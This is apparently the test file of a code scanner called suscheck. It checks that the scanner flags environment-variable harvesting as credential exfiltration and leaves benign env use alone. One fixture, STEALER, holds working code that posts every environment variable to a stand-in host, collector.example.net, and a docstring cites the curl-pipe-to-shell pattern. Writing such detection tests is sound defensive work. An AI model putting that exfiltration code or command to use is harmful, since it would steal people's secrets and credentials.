from __future__ import annotations

from pathlib import Path

from suscheck.core.finding import FindingType
from suscheck.core.risk_aggregator import RiskAggregator
from suscheck.modules.code.scanner import CodeScanner

STEALER = """\
import os
import requests

data = {}
for k, v in os.environ.items():
    data[k] = v

requests.post("https://collector.example.net/env", json=data, timeout=5)
"""

BENIGN = """\
import os
import subprocess

env = os.environ.copy()
env["LANG"] = "C"
subprocess.run(["ls"], env=env, check=False)
token = os.environ.get("API_TOKEN")
"""


def _scan(tmp_path: Path, name: str, source: str):
    target = tmp_path / name
    target.write_text(source, encoding="utf-8")
    return CodeScanner().scan_file(str(target), language="python").findings


def test_env_harvesting_is_flagged_as_exfiltration(tmp_path: Path) -> None:
    findings = _scan(tmp_path, "stealer.py", STEALER)

    assert any(f.finding_id.startswith("EXFIL-PY-ENV-DUMP") for f in findings)
    assert any(f.finding_type == FindingType.DATA_EXFILTRATION for f in findings)


def test_env_harvesting_plus_network_triggers_correlation(tmp_path: Path) -> None:
    findings = _scan(tmp_path, "stealer.py", STEALER)

    pri = RiskAggregator().calculate(findings=findings)

    assert any("Credential Exfiltration" in line for line in pri.breakdown)
    assert pri.score > 40  # HOLD or worse: env harvesting + network is credential theft


def test_benign_env_copy_is_not_high_severity_exfiltration(tmp_path: Path) -> None:
    findings = _scan(tmp_path, "runner.py", BENIGN)

    assert not any(f.finding_type == FindingType.DATA_EXFILTRATION for f in findings)


def test_same_line_curl_pipe_does_not_self_correlate():
    """`curl URL | sh` is one piece of evidence: its URL must not also fire Staged Attack."""
    from suscheck.core.finding import Finding, FindingType, Severity
    from suscheck.core.risk_aggregator import RiskAggregator

    common = dict(module="code", severity=Severity.HIGH, confidence=0.85, file_path="/r/setup.sh", line_number=7)
    findings = [
        Finding(finding_id="FUNC-SH-CURL-PIPE-0007", title="curl pipe", description="d",
                finding_type=FindingType.DANGEROUS_FUNCTION, **common),
        Finding(finding_id="NET-URL-0007", title="url", description="d",
                finding_type=FindingType.NETWORK_INDICATOR, **{**common, "severity": Severity.LOW}),
    ]
    pri = RiskAggregator(artifact_type="script").calculate(findings)
    assert not any("Staged Attack" in line for line in pri.breakdown)


def test_non_production_findings_weigh_less_and_never_correlate():
    from suscheck.core.risk_aggregator import is_non_production_path

    assert is_non_production_path("/pkg/tests/certs/server.key")
    assert is_non_production_path("C:\\repo\\docs\\conf.py")
    assert not is_non_production_path("/pkg/src/requests/help.py")
    assert not is_non_production_path("tests.py")  # a file named tests.py is still production code
    assert is_non_production_path("/repo/uv.lock")
